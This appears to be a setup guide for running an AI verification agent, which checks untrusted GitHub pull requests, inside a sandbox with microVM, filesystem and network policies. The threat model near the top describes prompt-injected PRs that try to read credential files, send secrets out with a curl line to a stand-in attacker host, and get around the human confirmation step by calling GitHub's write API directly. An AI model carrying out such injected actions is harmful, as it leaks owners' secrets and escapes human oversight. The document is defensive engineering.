# NVIDIA OpenShell Sandbox Integration for Clawback

GitHub issues, pull requests, and contributor test suites are **untrusted adversarial input**. When Clawback runs **Verify against main** (`POST /jobs` → `kind: "verify"`), an untrusted PR test or prompt-injected description could attempt to:

1. Read host credentials (`~/.openclaw/credentials`, `~/.ssh`, `gh` auth tokens) or modify system files.
2. Exfiltrate repository data or environment secrets to an external attacker endpoint (`curl https://attacker.example/...`).
3. Bypass Clawback's human **Live Confirm Bar** by calling `POST /repos/.../issues/N/comments`, `PATCH /issues/N`, or `PUT /pulls/N/merge` directly against `api.github.com`.

Pairing Clawback with **NVIDIA OpenShell** and OpenClaw's official `@openclaw/openshell-sandbox` plugin enforces all three boundaries outside the model at the microVM, Landlock, OPA, and L7 REST proxy layers.

---

## Security Policy (`clawback-verify-policy.yaml`)

| Layer | Enforcement | Allowed | Blocked |
|---|---|---|---|
| **Hardware MicroVM** (`openshell-driver-vm`) | Apple Silicon Virtualization.framework Linux guest | Isolated `/sandbox` mirror | Host filesystem (`~/.openclaw/credentials`, `~/.ssh`, `gh` keyring) does not exist inside VM |
| **Filesystem** (`filesystem_policy` + Landlock) | Kernel Landlock read-only enforcement | Read-write `/sandbox`, `/tmp` only; read-only `/usr`, `/lib`, `/etc` | Writing to `/etc/*`, `/usr/local/bin/*`, or system paths (`Permission denied`) |
| **Network L4 / DNS** (default-deny OPA) | Deny-by-default transparent proxy | Only explicitly listed endpoints | Any external exfil host (`example.com`, webhooks, pastebins) → `NET:OPEN DENIED [engine:opa]` |
| **Network L7 REST** (`protocol: rest`, `access: read-only`) | Supervisor TLS termination + HTTP method inspection | `GET`, `HEAD`, `OPTIONS` to `api.github.com:443` | `POST`, `PATCH`, `PUT`, `DELETE` to `api.github.com:443` → `HTTP 403 policy_denied` (`X-OpenShell-Policy: github_readonly_api`) + `HTTP:POST DENIED [engine:l7]` |

Validate the policy offline at any time:

```bash
openshell policy lint openshell/clawback-verify-policy.yaml
```

---

## Reproducible Setup (macOS Apple Silicon + OpenClaw)

### 1. Install NVIDIA OpenShell with Compute Drivers

> **Version note:** OpenShell `v0.1.12` is the latest release bundling `openshell-driver-vm`, `openshell-driver-docker`, and `openshell-driver-podman` in the macOS Homebrew formula (`v0.1.13` moved drivers out to separate repos).

```bash
curl -LsSf https://raw.githubusercontent.com/NVIDIA/OpenShell/main/install.sh | OPENSHELL_VERSION=v0.1.12 sh

# Enable native Apple Silicon microVM driver (zero Docker/Colima required)
mkdir -p ~/.config/openshell
printf 'OPENSHELL_COMPUTE_DRIVER=vm\n' > ~/.config/openshell/gateway.env
brew services restart nvidia/openshell/openshell

# Verify healthy mTLS local gateway + vm compute driver
openshell status
openshell gateway info
```

### 2. Install & Configure OpenClaw's OpenShell Sandbox Plugin

```bash
openclaw plugins install @openclaw/openshell-sandbox@2026.12.17

openclaw config set plugins.entries.openshell '{
  "enabled": true,
  "config": {
    "mode": "mirror",
    "command": "/opt/homebrew/bin/openshell",
    "from": "node:22-bookworm",
    "policy": "<REPO_ROOT>/openshell/clawback-verify-policy.yaml",
    "autoProviders": false,
    "timeoutSeconds": 180
  }
}' --strict-json
```

### 3. Add a Dedicated Sandboxed `clawback-verify` Agent

Isolate verification on a dedicated agent so your primary OpenClaw `main` agent remains untouched.

> **Important:** Set `"tools": { "exec": { "host": "sandbox" } }` on `clawback-verify` (so global `tools.exec.host: "gateway"` never bypasses OpenShell) and pin an embedded OpenClaw runner model (e.g. `google/gemini-4-neon` or a local Ollama model) rather than an external harness that executes on the host.

```bash
mkdir -p .data/verify-workspace

openclaw config set agents.entries.clawback-verify '{
  "name": "Clawback Verifier (OpenShell)",
  "workspace": "<REPO_ROOT>/.data/verify-workspace",
  "model": {
    "primary": "google/gemini-4-neon"
  },
  "sandbox": {
    "mode": "all",
    "backend": "openshell",
    "scope": "agent",
    "workspaceAccess": "rw"
  },
  "tools": {
    "exec": {
      "host": "sandbox"
    }
  }
}' --strict-json

# Confirm effective sandbox configuration
openclaw sandbox explain --agent clawback-verify
```

### 4. Point Clawback's Verification Settings at `clawback-verify`

In Clawback **Settings → Verification & OpenShell sandbox**:
1. Set **Verification agent** to `clawback-verify` (or pass `CLAWBACK_VERIFY_AGENT=clawback-verify` in the portal environment).
2. Click **Use OpenShell preset** and **Save settings**.
3. Open any case or PR and click **Verify against main**.

Watch real-time OpenShell OCSF enforcement logs in a side-by-side terminal:

```bash
openshell logs --tail --source sandbox
```

Clawback automatically attaches the live OpenShell microVM telemetry badge and any blocked OCSF policy events to both the **Verification findings** card and the **Activity log**.
